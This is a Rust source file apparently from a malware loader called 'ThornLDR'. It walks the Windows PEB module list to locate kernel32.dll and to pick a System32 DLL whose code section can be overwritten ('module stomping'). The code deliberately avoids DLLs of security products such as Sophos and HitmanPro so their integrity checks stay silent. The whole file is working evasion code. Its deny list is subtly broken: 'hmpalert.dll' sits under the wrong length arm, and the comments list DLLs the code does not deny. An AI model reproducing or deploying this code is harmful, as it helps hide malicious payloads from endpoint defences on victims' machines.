// peb_walk.rs — Find kernel32.dll base via PEB InLoadOrderModuleList.
//
// x64 offsets (stable since Windows Vista):
//   GS:[0x60]          → *PEB
//   PEB  + 0x18        → *PEB_LDR_DATA
//   LDR  + 0x10        → InLoadOrderModuleList LIST_ENTRY (head sentinel)
//   LDR_DATA_TABLE_ENTRY layout (InLoadOrderLinks at offset 0):
//     +0x00  InLoadOrderLinks.Flink  *mut LDTE
//     +0x30  DllBase                 *mut u8
//     +0x40  SizeOfImage             u32
//     +0x48  FullDllName.Length      u16   (byte count)
//     +0x50  FullDllName.Buffer      *const u16  (full path, e.g. C:\Windows\System32\foo.dll)
//     +0x58  BaseDllName.Length      u16   (byte count, not char count)
//     +0x60  BaseDllName.Buffer      *const u16

use core::arch::asm;
use crate::loader::{pe_num_sections, pe_first_section};

const SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const SCN_MEM_READ:    u32 = 0x4000_0000;

#[inline(always)]
unsafe fn get_peb() -> *mut u8 {
    let peb: *mut u8;
    asm!("mov {}, gs:[0x60]", out(reg) peb, options(nostack, nomem));
    peb
}

unsafe fn find_rx_section_size(module_base: *const u8) -> u32 {
    for i in 0..pe_num_sections(module_base) {
        let sec = pe_first_section(module_base).add(i as usize * 40);
        let chars = (sec.add(36) as *const u32).read_unaligned();

        if (chars & SCN_MEM_EXECUTE) != 0 && (chars & SCN_MEM_READ) != 0
        {
            return (sec.add(8) as *const u32).read_unaligned();
        }
    }
    0
}

/// Return true only if the DLL lives directly in System32 or SysWOW64.
///
/// Security products install hook DLLs into subdirectories of System32, e.g.:
///   C:\Windows\System32\SophosED\SophosED.dll
///   C:\Windows\System32\HitmanPro.Alert\hmpalert.dll
/// Legitimate Windows DLLs are always flat:
///   C:\Windows\System32\msvcp_win.dll
///
/// The check: the 8 UTF-16 chars immediately before the last backslash
/// (i.e. the parent directory's final component) must be "system32" or "syswow64".
/// full_name_chars = total chars, base_chars = chars in the basename portion.
/// Last backslash is at index: full_name_chars - base_chars - 1
#[inline(always)]
unsafe fn is_in_system32(
    full_buf:        *const u16,
    full_name_chars: usize,
    base_chars:      usize,
) -> bool {
    // Need at least: 8 (dir suffix) + 1 (backslash) + 1 (basename char)
    if full_buf.is_null() || full_name_chars < base_chars + 9 { return false; }
    let slash_idx = full_name_chars - base_chars - 1;
    if slash_idx < 8 { return false; }

    const SYS32:   [u16; 8] = [b's' as u16, b'y' as u16, b's' as u16, b't' as u16,
                                b'e' as u16, b'm' as u16, b'3' as u16, b'2' as u16];
    const SYSWOW:  [u16; 8] = [b's' as u16, b'y' as u16, b's' as u16, b'w' as u16,
                                b'o' as u16, b'w' as u16, b'6' as u16, b'4' as u16];

    let start = slash_idx - 8;
    let mut matches_sys32  = true;
    let mut matches_syswow = true;
    let mut i = 0;
    while i < 8 {
        let c = *full_buf.add(start + i);
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != SYS32[i]  { matches_sys32  = false; }
        if cl != SYSWOW[i] { matches_syswow = false; }
        if !matches_sys32 && !matches_syswow { return false; }
        i += 1;
    }
    true
}

/// Case-insensitive UTF-16 vs ASCII comparison (buf must have at least ascii.len() chars).
#[inline(always)]
unsafe fn utf16_eq_ascii(buf: *const u16, ascii: &[u8]) -> bool {
    let n = ascii.len();
    let mut i = 0;
    while i < n {
        let c = *buf.add(i);
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != ascii[i] as u16 { return false; }
        i += 1;
    }
    true
}

/// Return true for DLLs that must never be stomped.
///
/// Deny list rationale:
///   ntdll / kernel32 / kernelbase — core OS, always active
///   user32 / win32u               — message dispatch; active even with OEP patch
///   gdi32 / gdi32full             — GDI; called by theme/DWM background threads
///   combase                       — COM apartment thread is often alive
///   uxtheme                       — theme hooks; called by DWM/CSR threads
///
/// Safe stomp targets (no background threads): msvcp_win, ucrtbase, etc.
// Threads in the target process are suspended before ThornLDR stomps,
// so we only need to deny DLLs that ThornLDR itself calls (kernel32,
// ntdll, kernelbase) and security products with self-integrity checks.
unsafe fn is_denied(buf: *const u16, chars: usize) -> bool {
    match chars {
        9  => utf16_eq_ascii(buf, b"ntdll.dll"),
        11 => utf16_eq_ascii(buf, b"hmpalert.dll"),
        12 => utf16_eq_ascii(buf, b"kernel32.dll"),
        14 => utf16_eq_ascii(buf, b"kernelbase.dll"),
        _  => false,
    }
}

pub(crate) unsafe fn find_stomp_target(size_of_image: usize, self_addr: *const u8) -> *const u8 {
    let peb = get_peb();
    // PEB + 0x18 = *PEB_LDR_DATA
    let ldr = (peb.add(0x18) as *const *mut u8).read();
    // LDR + 0x10 = InLoadOrderModuleList head (LIST_ENTRY sentinel)
    let head = ldr.add(0x10) as *mut *mut u8;

    // Walk the circular doubly-linked list.  Each Flink points to the
    // InLoadOrderLinks field of the next LDR_DATA_TABLE_ENTRY, which is
    // at offset 0, so the Flink value IS the LDR_DATA_TABLE_ENTRY pointer.
    let mut entry = (*head) as *mut u8;

    while entry as *mut *mut u8 != head {
        // FullDllName (full path) at entry + 0x48 / 0x50
        let full_name_bytes = (entry.add(0x48) as *const u16).read_unaligned() as usize;
        let full_name_buf   = (entry.add(0x50) as *const *const u16).read_unaligned();
        // BaseDllName.Length (u16, in bytes) at entry + 0x58
        let name_bytes = (entry.add(0x58) as *const u16).read_unaligned() as usize;
        // BaseDllName.Buffer at entry + 0x60
        let name_buf   = (entry.add(0x60) as *const *const u16).read_unaligned();
        // DllBase at entry + 0x30
        let dll_base   = (entry.add(0x30) as *const *const u8).read_unaligned();
        // SizeOfImage at entry + 0x40 (ULONG in LDTE)
        let ldte_size  = (entry.add(0x40) as *const u32).read_unaligned() as usize;

        // Length is in bytes; each UTF-16 char is 2 bytes
        let name_chars      = name_bytes      / 2;
        let full_name_chars = full_name_bytes / 2;

        // Skip the module we are currently executing from — stomping it would
        // overwrite ThornLDR's own code while it is still running.
        let is_self = !dll_base.is_null()
            && self_addr >= dll_base
            && self_addr <  dll_base.add(ldte_size);

        if !is_self
            && !name_buf.is_null()
            && find_rx_section_size(dll_base) >= size_of_image as u32
            && !is_denied(name_buf, name_chars)
            // Only stomp DLLs that sit directly in System32/SysWOW64.
            // Security products install hook DLLs into subdirectories
            // (e.g. System32\SophosED\SophosED.dll) — those have
            // self-integrity checks that crash the process on stomp.
            && is_in_system32(full_name_buf, full_name_chars, name_chars)
        {
            return dll_base;
        }

        // Advance: InLoadOrderLinks.Flink is at offset 0
        entry = (*( entry as *const *mut u8 )) as *mut u8;
    }

    core::ptr::null()
}

/// Compare a UTF-16 buffer (length = `chars` UTF-16 code units)
/// against "kernel32.dll" case-insensitively.
#[inline(always)]
unsafe fn is_kernel32(buf: *const u16, chars: usize) -> bool {
    // "kernel32.dll" = 12 UTF-16 code units
    const NAME: [u16; 12] = [
        b'k' as u16, b'e' as u16, b'r' as u16, b'n' as u16,
        b'e' as u16, b'l' as u16, b'3' as u16, b'2' as u16,
        b'.'  as u16, b'd' as u16, b'l' as u16, b'l' as u16,
    ];
    if chars != 12 { return false; }
    let mut i = 0;
    while i < 12 {
        let c = *buf.add(i);
        // Lowercase the character (A-Z → a-z)
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != NAME[i] { return false; }
        i += 1;
    }
    true
}

/// Return the base address of kernel32.dll, or null on failure.
#[inline(always)]
pub unsafe fn find_kernel32() -> *const u8 {
    let peb = get_peb();
    // PEB + 0x18 = *PEB_LDR_DATA
    let ldr = (peb.add(0x18) as *const *mut u8).read();
    // LDR + 0x10 = InLoadOrderModuleList head (LIST_ENTRY sentinel)
    let head = ldr.add(0x10) as *mut *mut u8;

    // Walk the circular doubly-linked list.  Each Flink points to the
    // InLoadOrderLinks field of the next LDR_DATA_TABLE_ENTRY, which is
    // at offset 0, so the Flink value IS the LDR_DATA_TABLE_ENTRY pointer.
    let mut entry = (*head) as *mut u8;

    while entry as *mut *mut u8 != head {
        // BaseDllName.Length (u16, in bytes) at entry + 0x58
        let name_bytes = (entry.add(0x58) as *const u16).read_unaligned() as usize;
        // BaseDllName.Buffer at entry + 0x60
        let name_buf   = (entry.add(0x60) as *const *const u16).read_unaligned();
        // DllBase at entry + 0x30
        let dll_base   = (entry.add(0x30) as *const *const u8).read_unaligned();

        // Length is in bytes; each UTF-16 char is 2 bytes
        let name_chars = name_bytes / 2;

        if !name_buf.is_null() && is_kernel32(name_buf, name_chars) {
            return dll_base;
        }

        // Advance: InLoadOrderLinks.Flink is at offset 0
        entry = (*( entry as *const *mut u8 )) as *mut u8;
    }

    core::ptr::null()
}
